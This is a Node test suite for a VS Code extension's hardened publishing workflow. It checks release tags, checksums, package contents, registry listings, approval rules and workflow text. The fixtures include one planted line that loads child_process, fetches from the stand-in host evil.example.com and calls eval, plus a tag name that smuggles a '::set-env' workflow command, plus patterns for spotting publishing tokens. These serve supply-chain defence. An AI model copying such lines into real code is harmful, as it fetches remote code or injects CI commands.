// Tests of the publishing run (specs/release): the release check, the contents check, the login check, the listing check,
// the hourly watch and the two workflows.
// Nothing here uses the network or waits: fetch and the clock are stand-ins.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, readFileSync, readdirSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { checkIdentity, checkSum, download, identities, plan, sha256, versionOf } from './publish/release.mjs';
import { checkListing } from './publish/listing.mjs';
import { checkLogin } from './publish/login.mjs';
import { checkContents, previous, report, unpack } from './publish/contents.mjs';
import { watch } from './publish/watch.mjs';
import { checkApproval } from './publish/approval.mjs';

const ROOT = join(dirname(fileURLToPath(import.meta.url)), '..');
const MINUTE = 60_000;
const quiet = () => {};
const reply = (status, body = '') => new Response(status === 200 ? body : null, { status });

/** A clock that moves only when the code sleeps. */
function clock() {
  let t = 0;
  return { now: () => t, sleep: async (ms) => { t += ms; }, minutes: () => t / MINUTE };
}

/** Builds a .vsix with the two descriptions and returns what the release check reads from it. */
function identitiesOf(pkg, manifest = pkg) {
  const dir = mkdtempSync(join(tmpdir(), 'kgl-vsix-'));
  try {
    mkdirSync(join(dir, 'extension'));
    writeFileSync(join(dir, 'extension/package.json'), JSON.stringify(pkg));
    writeFileSync(join(dir, 'extension.vsixmanifest'),
      `<?xml version="1.0"?><PackageManifest Version="2.0.0"><Metadata><Identity Language="en-US" Id="${manifest.name}" Version="${manifest.version}" Publisher="${manifest.publisher}" /></Metadata></PackageManifest>`);
    execFileSync('zip', ['-q', '-r', 'a.vsix', 'extension', 'extension.vsixmanifest'], { cwd: dir });
    return identities(join(dir, 'a.vsix'));
  } finally {
    rmSync(dir, { recursive: true });
  }
}
const KGL = { publisher: 'voyaxs-lab', name: 'kgl-vscode', version: '0.2.4' };

const released = (tag, more) => plan({ event: 'release', ref: `refs/tags/${tag}`, ...more });

test('RELEASE-PUBLISH-004: a preview tag publishes nothing, a plain version does', () => {
  assert.deepEqual(released('v0.3.0'), { tag: 'v0.3.0', version: '0.3.0', action: 'publish' });
  for (const tag of ['v0.3.0-rc.1', 'v0.3', 'v0.3.0.1', 'v01.2.3', 'v0.3.0+build', 'vnext', '0.3.0']) {
    assert.equal(versionOf(tag), null, tag);
    assert.equal(released(tag).action, 'none', tag);
  }
});

test('RELEASE-PUBLISH-004: a release that GitHub marks as a pre-release publishes nothing', () => {
  assert.equal(released('v0.3.0', { prerelease: true }).action, 'none');
});

test('a run by hand rehearses unless it says publish', () => {
  const hand = (more) => plan({ event: 'workflow_dispatch', ref: 'refs/heads/main', tagInput: 'v0.2.3', ...more });
  assert.equal(hand().action, 'rehearse');
  assert.equal(hand({ mode: 'rehearse' }).action, 'rehearse');
  assert.equal(hand({ mode: 'publish' }).action, 'publish');
  assert.throws(() => hand({ tagInput: '' }), /give the release tag/);
  assert.throws(() => hand({ mode: 'auto' }), /unknown mode/);
});

test('RELEASE-PUBLISH-003: a run that no release started never publishes', () => {
  // the inputs are for runs by hand: they cannot turn a push into a release
  for (const event of ['push', 'schedule', 'workflow_run', undefined]) {
    assert.throws(() => plan({ event, ref: 'refs/tags/v0.2.4', tagInput: 'v0.2.4', mode: 'publish' }), /never publishes/, event);
  }
  assert.throws(() => plan({ event: 'release', ref: 'refs/heads/main', tagInput: 'v0.2.4', mode: 'publish' }), /has no tag/);
});

test('RELEASE-PUBLISH-015: a run started by a pull request is refused', () => {
  for (const event of ['pull_request', 'pull_request_target']) {
    assert.throws(() => plan({ event, ref: 'refs/pull/9/merge', tagInput: 'v0.2.4', mode: 'publish' }), /never publishes/);
  }
});

test('a tag name cannot smuggle a workflow command into the log', () => {
  assert.doesNotMatch(released('v1\n::set-env name=A::b').tag, /[:\n]/);
});

test('RELEASE-PUBLISH-005: a file that does not match its checksum is refused by name', () => {
  const file = 'kgl-vscode-0.2.4.vsix';
  const good = Buffer.from('the released file');
  const sums = `${'0'.repeat(64)}  kgl-0.2.4-linux-x64.tar.gz\n${sha256(good)}  ${file}\n`;
  assert.equal(checkSum(file, good, sums), sha256(good));
  assert.throws(() => checkSum(file, Buffer.from('the released filE'), sums), /kgl-vscode-0\.2\.4\.vsix does not match/);
  assert.throws(() => checkSum(file, good, sums.split('\n')[0]), /no line for kgl-vscode-0\.2\.4\.vsix/);
});

test('RELEASE-PUBLISH-006: a package of another version or another extension is refused', () => {
  checkIdentity(identitiesOf(KGL), '0.2.4');
  const old = { ...KGL, version: '0.2.3' };
  assert.throws(() => checkIdentity(identitiesOf(old), '0.2.4'), /version 0\.2\.4.*says 0\.2\.3/);
  assert.throws(() => checkIdentity(identitiesOf(KGL, old), '0.2.4'), /extension\.vsixmanifest.*says 0\.2\.3/);
  assert.throws(() => checkIdentity(identitiesOf({ ...KGL, publisher: 'someone' }), '0.2.4'), /someone\.kgl-vscode, not voyaxs-lab\.kgl-vscode/);
  assert.throws(() => checkIdentity(identitiesOf(KGL, { ...KGL, name: 'other' }), '0.2.4'), /voyaxs-lab\.other, not/);
});

test('RELEASE-PUBLISH-007: the run waits until the files are there', async () => {
  const c = clock();
  const fetch = async (url) => (c.minutes() < 5 ? reply(404) : reply(200, url.endsWith('SHA256SUMS') ? 'sums' : 'vsix'));
  const got = await download({ tag: 'v0.2.4', version: '0.2.4' }, { fetch, log: quiet, ...c });
  assert.equal(got.sums, 'sums');
  assert.equal(got.vsix.toString(), 'vsix');
  assert.equal(c.minutes(), 5);
});

test('RELEASE-PUBLISH-008: after 15 minutes the run fails and names the missing file', async () => {
  const c = clock();
  const fetch = async (url) => (url.endsWith('SHA256SUMS') ? reply(200, 'sums') : reply(404));
  await assert.rejects(download({ tag: 'v0.2.4', version: '0.2.4' }, { fetch, log: quiet, ...c }), /15 minutes \(kgl-vscode-0\.2\.4\.vsix: not there\)/);
  assert.equal(c.minutes(), 15);
});

/** A registry that lists the version from a given minute and serves `file`. */
function registry(kind, c, { from = 0, file = 'released', flags = 'validated' } = {}) {
  return async (url) => {
    const listed = c.minutes() >= from;
    if (url.endsWith('/extensionquery')) {
      return reply(200, JSON.stringify({ results: [{ extensions: [{ versions: [{ version: '0.2.3', flags: 'validated' }, ...(listed ? [{ version: '0.2.4', flags }] : [])] }] }] }));
    }
    if (url.endsWith('/kgl-vscode/0.2.4')) return listed ? reply(200, JSON.stringify({ files: { download: 'https://open-vsx.org/file.vsix' } })) : reply(404);
    return reply(200, file);
  };
}
const RELEASE = { version: '0.2.4', sha256: sha256(Buffer.from('released')) };

for (const kind of ['marketplace', 'open-vsx']) {
  test(`RELEASE-PUBLISH-013: ${kind} must serve the released file`, async () => {
    const c = clock();
    await checkListing(kind, RELEASE, { fetch: registry(kind, c, { from: 3 }), log: quiet, ...c });
    assert.equal(c.minutes(), 3);
    await assert.rejects(checkListing(kind, RELEASE, { fetch: registry(kind, c, { file: 'another' }), log: quiet, ...c }), /serves another file/);
  });

  test(`RELEASE-PUBLISH-014: ${kind} that does not list the version in 30 minutes fails the run`, async () => {
    const c = clock();
    await assert.rejects(checkListing(kind, RELEASE, { fetch: registry(kind, c, { from: Infinity }), log: quiet, ...c }), /30 minutes.*still be checking the file/);
    assert.equal(c.minutes(), 30);
  });
}

test('RELEASE-PUBLISH-014: a Marketplace version that is still being scanned is not listed yet', async () => {
  const c = clock();
  await assert.rejects(checkListing('marketplace', RELEASE, { fetch: registry('marketplace', c, { flags: 'none' }), log: quiet, ...c }), /30 minutes/);
});

test('the login check asks the registry, says so without the token, and fails when the registry refuses', async () => {
  const said = [];
  const run = (token) => checkLogin('marketplace', { logins: { marketplace: { title: 'The shop', token } }, log: (line) => said.push(line) });
  await run(async () => 'short-lived-value');
  assert.match(said.join('\n'), /The shop lets this run publish voyaxs-lab\.kgl-vscode\. Nothing was published/);
  assert.doesNotMatch(said.join('\n'), /short-lived-value/);
  await assert.rejects(run(async () => { throw new Error('no policy matches'); }), /no policy matches/);
  await assert.rejects(run(async () => ''), /gave no publishing token/);
  await assert.rejects(checkLogin('other'), /unknown registry other/);
});

test('RELEASE-PUBLISH-018: a run stops when the approval of the owner is not really set', () => {
  const good = {
    can_admins_bypass: false,
    deployment_branch_policy: { protected_branches: false, custom_branch_policies: true },
    protection_rules: [{ type: 'required_reviewers', reviewers: [{ type: 'User' }] }, { type: 'branch_policy' }],
  };
  checkApproval(good);
  assert.throws(() => checkApproval(null), /does not exist/);
  // what GitHub makes by itself when a job names an environment that is not there
  assert.throws(() => checkApproval({ can_admins_bypass: true, deployment_branch_policy: null, protection_rules: [] }), /no required reviewer; administrators may bypass its rules; it is not limited/);
  assert.throws(() => checkApproval({ ...good, protection_rules: [{ type: 'required_reviewers', reviewers: [] }] }), /no required reviewer/);
  assert.throws(() => checkApproval({ ...good, can_admins_bypass: undefined }), /bypass/);
});

// --- what is inside the package -------------------------------------------------------------------------
const PKG = { ...KGL, main: './dist/extension.js', activationEvents: ['onWebviewPanel:kgl.preview'] };
/** The files of a small but complete extension; `more` adds or replaces some. */
const inside = (more = {}, pkg = PKG) => new Map(Object.entries({
  'extension.vsixmanifest': '<Property Id="Microsoft.VisualStudio.Code.ExtensionPack" Value="" />',
  'extension/package.json': JSON.stringify(pkg),
  'extension/dist/extension.js': 'const a = require("vscode");',
  'extension/bin/linux-x64/kgl-lsp': 'binary',
  ...more,
}).map(([name, text]) => [name, Buffer.from(text)]));

test('RELEASE-PUBLISH-016: a file that does not belong in the extension is refused by name', () => {
  checkContents(inside());
  for (const name of ['extension/install.sh', 'extension/dist/helper.js', 'extension/node_modules/x/index.js', 'extension/bin/linux-x64/other', 'extension/media/run.js', 'extension/bin/win32-x64/kgl-lsp']) {
    assert.throws(() => checkContents(inside({ [name]: 'x' })), (e) => e.message.includes(`${name} does not belong`), name);
  }
});

test('RELEASE-PUBLISH-016: settings that run code the user did not ask for are refused', () => {
  const refused = (change, why) => assert.throws(() => checkContents(inside({}, { ...PKG, ...change })), why, JSON.stringify(change));
  refused({ scripts: { 'vscode:uninstall': 'node x' } }, /sets "scripts"/);
  refused({ activationEvents: ['*'] }, /starts by itself/);
  refused({ activationEvents: ['onStartupFinished'] }, /starts by itself/);
  refused({ main: './media/x.js' }, /not \.\/dist\/extension\.js/);
  refused({ extensionDependencies: ['someone.else'] }, /sets "extensionDependencies"/);
  refused({ extensionPack: ['someone.else'] }, /sets "extensionPack"/);
  assert.throws(() => checkContents(inside({ 'extension.vsixmanifest': '<Property Id="Microsoft.VisualStudio.Code.ExtensionPack" Value="someone.else" />' })), /manifest sets ExtensionPack/);
});

test('RELEASE-PUBLISH-016: a link in the package is refused', () => {
  const dir = mkdtempSync(join(tmpdir(), 'kgl-link-'));
  try {
    mkdirSync(join(dir, 'extension'));
    symlinkSync('/etc/hostname', join(dir, 'extension/readme.md'));
    execFileSync('zip', ['-q', '-y', '-r', 'a.vsix', 'extension'], { cwd: dir });
    assert.throws(() => unpack(join(dir, 'a.vsix')), /readme\.md in the \.vsix is not a plain file/);
  } finally {
    rmSync(dir, { recursive: true });
  }
});

test('RELEASE-PUBLISH-017: the report names new files, addresses, modules and settings', () => {
  const before = { version: '0.2.3', files: inside() };
  const now = inside({
    'extension/dist/extension.js': 'const a = require("vscode"); require("child_process"); fetch("https://evil.example.com/x"); eval(b)',
    'extension/bin/linux-x64/kgl-lsp': 'binary http://10.1.2.3/y',
    'extension/media/new.png': 'x',
  }, { ...PKG, license: 'other' });
  const text = report('0.2.4', now, before);
  for (const part of ['Compared with 0.2.3', '`extension/media/new.png`', '`10.1.2.3`, `evil.example.com`', '`child_process`', 'eval( 0 → 1', 'license: (none) → "other"', '`extension/dist/extension.js`']) assert.ok(text.includes(part), part);
  assert.match(report('0.2.4', inside(), before), /New internet addresses\*\* \| none/);
  assert.match(report('0.2.4', inside(), undefined, 'the shop is down'), /Not compared with an earlier version: the shop is down/);
});

/** Both registries and the releases page: `listed` is { version: { file, target } }, `released` the versions with a release. */
function shops({ listed, released = Object.keys(listed), file = 'released', down = 0 }) {
  let failures = down;
  return async (url) => {
    if (failures-- > 0) return reply(500);
    const all = Object.entries(listed).map(([version, v]) => ({ version, targetPlatform: v.target }));
    if (url.endsWith('/extensionquery')) return reply(200, JSON.stringify({ results: [{ extensions: [{ versions: all.map((v) => ({ ...v, flags: 'validated' })) }] }] }));
    if (url.includes('/-/query?')) return reply(200, JSON.stringify({ extensions: all.map((v) => ({ ...v, files: { download: `https://open-vsx.org/${v.version}/file` } })) }));
    const sums = /releases\/download\/v([\d.]+)\/SHA256SUMS$/.exec(url)?.[1];
    if (sums) return released.includes(sums) ? reply(200, `${sha256(Buffer.from(file))}  kgl-vscode-${sums}.vsix\n`) : reply(404);
    return reply(200, listed[/\/(\d+\.\d+\.\d+)\//.exec(url)[1]].file ?? file);
  };
}

test('RELEASE-PUBLISH-017: the report compares with the version before this one, not with itself or a newer one', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'kgl-previous-'));
  try {
    mkdirSync(join(dir, 'extension'));
    writeFileSync(join(dir, 'extension/readme.md'), 'old');
    execFileSync('zip', ['-q', '-r', 'a.vsix', 'extension'], { cwd: dir });
    const file = readFileSync(join(dir, 'a.vsix'));
    const fetch = shops({ listed: { '0.2.9': {}, '0.2.10': { file }, '0.2.11': {}, '0.3.0': {} } });
    const found = await previous('0.2.11', fetch);
    assert.equal(found.version, '0.2.10');
    assert.equal(String(found.files.get('extension/readme.md')), 'old');
    assert.equal(await previous('0.2.9', fetch), undefined);
  } finally {
    rmSync(dir, { recursive: true });
  }
});

const look = async (world) => {
  const said = [];
  const well = await watch({ fetch: shops(world), log: (line) => said.push(line), sleep: async () => {} });
  return { well, said: said.join('\n') };
};

test('RELEASE-PUBLISH-019: the watch is content when every version is a release with the same file', async () => {
  assert.equal((await look({ listed: { '0.2.3': {}, '0.2.2': {} } })).well, true);
  assert.equal((await look({ listed: { '0.2.3': {} }, down: 2 })).well, true, 'a registry that is down for a moment is no alarm');
});

test('RELEASE-PUBLISH-019: the watch reports a version that is not ours', async () => {
  for (const [world, why] of [
    [{ listed: { '18.95.0': {}, '0.2.3': {} }, released: ['0.2.3'] }, /ALARM: 18\.95\.0 on Open VSX: there is no release v18\.95\.0/],
    [{ listed: { '0.2.3': { file: 'another' } } }, /ALARM: 0\.2\.3 on the Visual Studio Marketplace: .*does not match its checksum/],
    [{ listed: { '0.2.3': { target: 'win32-x64' } } }, /ALARM: 0\.2\.3 for win32-x64 .*never publish a file for one system/],
    [{ listed: { '0.3.0-rc.1': {} } }, /never publish such a version/],
    [{ listed: {} }, /lists no version at all/],
    [{ listed: { '0.2.3': {} }, down: 99 }, /Could not look at/],
  ]) {
    const { well, said } = await look(world);
    assert.equal(well, false, said);
    assert.match(said, why);
  }
});

// --- .github/workflows/publish.yml, read as text: this repository has no YAML parser ---------------------
const WORKFLOW = '.github/workflows/publish.yml';
const WATCH = '.github/workflows/watch.yml';
const linesOf = (file) => readFileSync(join(ROOT, file), 'utf8').split('\n').map((l) => l.replace(/(^|\s)#.*$/, '').trimEnd()).filter(Boolean);
const lines = linesOf(WORKFLOW);
const all = lines.join('\n');
/** The lines under the line `key`, up to the next line that is indented as little. */
const block = (key) => {
  const at = lines.indexOf(key);
  assert.ok(at >= 0, key);
  const depth = /^ */.exec(key)[0].length;
  const end = lines.findIndex((l, i) => i > at && /^ */.exec(l)[0].length <= depth);
  return lines.slice(at + 1, end < 0 ? undefined : end);
};
const keys = (key, depth) => block(key).map((l) => new RegExp(`^ {${depth}}([\\w-]+):`).exec(l)?.[1]).filter(Boolean);
/** The one step with this name, as text. */
const step = (job, name) => {
  const text = block(`  ${job}:`);
  const at = text.indexOf(`      - name: ${name}`);
  assert.ok(at >= 0, `${job}: ${name}`);
  const end = text.findIndex((l, i) => i > at && /^ {6}- /.test(l));
  return text.slice(at, end < 0 ? undefined : end).join('\n');
};
const REGISTRY_JOBS = [
  ['marketplace', 'marketplace', 'vsce publish --oidc --skip-duplicate'],
  ['openvsx', 'open-vsx', 'ovsx publish --trusted-publishing --skip-duplicate'],
];

test('RELEASE-PUBLISH-003: only a published release or a run by hand starts the workflow', () => {
  assert.deepEqual(keys('on:', 2), ['release', 'workflow_dispatch']);
  assert.deepEqual(block('  release:'), ['    types: [published]']);
});

test('RELEASE-PUBLISH-015: a pull request does not start the workflow', () => {
  assert.doesNotMatch(all, /pull_request/);
});

test('RELEASE-PUBLISH-009: the registry jobs do not depend on each other', () => {
  assert.deepEqual(keys('jobs:', 2), ['check', 'marketplace', 'openvsx']);
  assert.deepEqual(lines.filter((l) => /^ +needs:/.test(l)), ['    needs: check', '    needs: check']);
  assert.doesNotMatch(all, /always\(\)|continue-on-error/);
});

test('both jobs publish only when the action says so, skip a version that is there, and compare the listing', () => {
  for (const [job, registryName, command] of REGISTRY_JOBS) {
    const text = block(`  ${job}:`).join('\n');
    assert.match(text, /\n {4}if: needs\.check\.outputs\.action != 'none'\n/, job);
    assert.match(text, /npm ci --ignore-scripts/, job);
    assert.match(step(job, 'Publish'), /if: env\.ACTION == 'publish'\n/, job);
    assert.ok(step(job, 'Publish').includes(`./node_modules/.bin/${command} `), job);
    assert.match(step(job, 'Wait for the listing and compare its file'), new RegExp(`if: env\\.ACTION == 'publish'\\n +run: node scripts/publish/listing\\.mjs ${registryName} `), job);
    assert.match(step(job, 'Check the right to publish'), new RegExp(`if: env\\.ACTION == 'rehearse'\\n +run: node scripts/publish/login\\.mjs ${registryName}$`), job);
    assert.equal(text.match(/\b(?:vsce|ovsx) publish\b/g).length, 1, `${job} publishes in one place`);
  }
});

test('only the two registry jobs can prove who they are, and only inside the guarded environment', () => {
  assert.deepEqual(block('permissions:'), ['  contents: read']);
  assert.equal(all.match(/id-token: write/g).length, 2);
  assert.match(block('  check:').join('\n'), /\n {4}permissions:\n {6}contents: read\n {6}actions: read\n {4}\w/);
  assert.doesNotMatch(block('  check:').join('\n'), /environment:|: write/);
  for (const [job] of REGISTRY_JOBS) {
    assert.deepEqual(block(`  ${job}:`).filter((l) => /^ {4}environment:/.test(l)), ['    environment: publish'], job);
    assert.match(block(`  ${job}:`).join('\n'), /\n {4}permissions:\n {6}contents: read\n {6}id-token: write\n/, job);
  }
});

test('the workflow uses no stored key', () => {
  assert.doesNotMatch(all, /secrets[.[]|VSCE_PAT|OVSX_PAT|--pat\b|\s-p\s|--azure-credential/);
});

test('both workflows run only pinned actions of GitHub, use no cache and put no run data into a script', () => {
  for (const file of [WORKFLOW, WATCH]) {
    const text = linesOf(file);
    const uses = text.filter((l) => /\buses:/.test(l));
    assert.ok(uses.length > 0);
    for (const line of uses) assert.match(line, /uses: actions\/[\w-]+@[0-9a-f]{40}$/, line);
    for (const line of text.filter((l) => /\brun: /.test(l))) assert.doesNotMatch(line, /\$\{\{/, line);
    assert.doesNotMatch(text.join('\n'), /run: [|>]/); // one command a step, so the line above sees all of it
    // a cache is how the TanStack release was poisoned in May 2026
    assert.doesNotMatch(text.join('\n'), /actions\/cache@|^\s+cache:/m);
    assert.equal(text.filter((l) => /setup-node@/.test(l)).length, text.filter((l) => /package-manager-cache: false/.test(l)).length, file);
  }
});

test('RELEASE-PUBLISH-018: the approval rule is checked first, in every run', () => {
  assert.doesNotMatch(step('check', 'Check that the owner has to approve'), /\bif:/);
  const check = block('  check:').join('\n');
  assert.ok(check.indexOf('approval.mjs') > 0 && check.indexOf('approval.mjs') < check.indexOf('release.mjs'));
});

test('RELEASE-PUBLISH-016: the contents are checked before a registry job can start', () => {
  const check = block('  check:').join('\n');
  assert.match(step('check', 'Look inside the file and report what changed'), /if: steps\.read\.outputs\.action != 'none'\n +run: node scripts\/publish\/contents\.mjs /);
  assert.ok(check.indexOf('contents.mjs') > check.indexOf('release.mjs') && check.indexOf('contents.mjs') < check.indexOf('upload-artifact@'));
});

test('RELEASE-PUBLISH-019: the watch runs every hour and can change nothing', () => {
  const text = linesOf(WATCH).join('\n');
  assert.match(text, /\non:\n {2}schedule:\n {4}- cron: '\d+ \* \* \* \*'\n {2}workflow_dispatch:\n/);
  assert.equal(text.match(/permissions:/g).length, 1);
  assert.match(text, /\npermissions:\n {2}contents: read\n/);
  assert.doesNotMatch(text, /secrets[.[]|id-token|environment:/);
});

test('no identity and no token is written in the publishing files', () => {
  const files = [WORKFLOW, WATCH, ...['scripts/publish', 'specs/release'].flatMap((d) => readdirSync(join(ROOT, d), { withFileTypes: true }).filter((e) => e.isFile()).map((e) => `${d}/${e.name}`))];
  for (const file of files) {
    const text = readFileSync(join(ROOT, file), 'utf8');
    assert.deepEqual(text.match(/\b[0-9a-f]{8}-(?:[0-9a-f]{4}-){3}[0-9a-f]{12}\b/gi) ?? [], [], `${file} holds an account ID`);
    assert.doesNotMatch(text, /\b(?:OVSX|VSCE)_PAT\s*[:=]\s*\S/, `${file} sets a token`);
    assert.doesNotMatch(text, /\bovsxat_[\w-]{8,}/, `${file} holds an Open VSX token`);
  }
});
